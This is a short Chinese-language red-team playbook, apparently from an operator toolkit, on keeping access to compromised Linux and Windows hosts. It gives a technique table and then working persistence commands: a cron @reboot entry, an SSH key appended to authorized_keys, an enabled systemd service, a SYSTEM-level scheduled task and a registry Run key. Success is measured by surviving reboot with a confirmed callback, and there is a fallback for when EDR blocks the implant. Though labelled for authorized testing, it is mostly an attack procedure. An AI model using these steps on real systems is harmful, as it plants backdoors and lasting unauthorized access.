## 决策表

| 系统 | 方式 | 检测点 |
| --- | --- | --- |
| Windows | 计划任务/服务/Run/WMI | 创建事件、命令行 |
| Linux | cron/systemd/rc/profile | 文件写入、服务启用 |
| 账号 | 新建用户/SSH key | 账号与授权文件 |
| 容器 | 挂载/entrypoint | 镜像与启动参数 |

## 最小可执行串（授权环境）

```bash
# Linux
(crontab -l; echo '@reboot /path/agent') | crontab -
echo 'ssh-rsa AAAA...' >> ~/.ssh/authorized_keys
systemctl enable /etc/systemd/system/agent.service

# Windows
schtasks /create /tn Agent /tr C:\path\agent.exe /sc onlogon /ru SYSTEM
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Agent /d C:\path\agent.exe
```

## 判据

- `hit`：重启/重新登录后仍存活，且回连验证成功
- 记录：落地路径、触发条件、回连命令、清理方式
- 只写入未验证：`unverified`

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 重启失效 | 检查触发条件/权限 |
| 被 EDR 拦 | 转 `rift-edr` 评估遥测 |
| 无权限 | 换用户级位置 |
| 清理不净 | 列清单逐项删除并复测 |
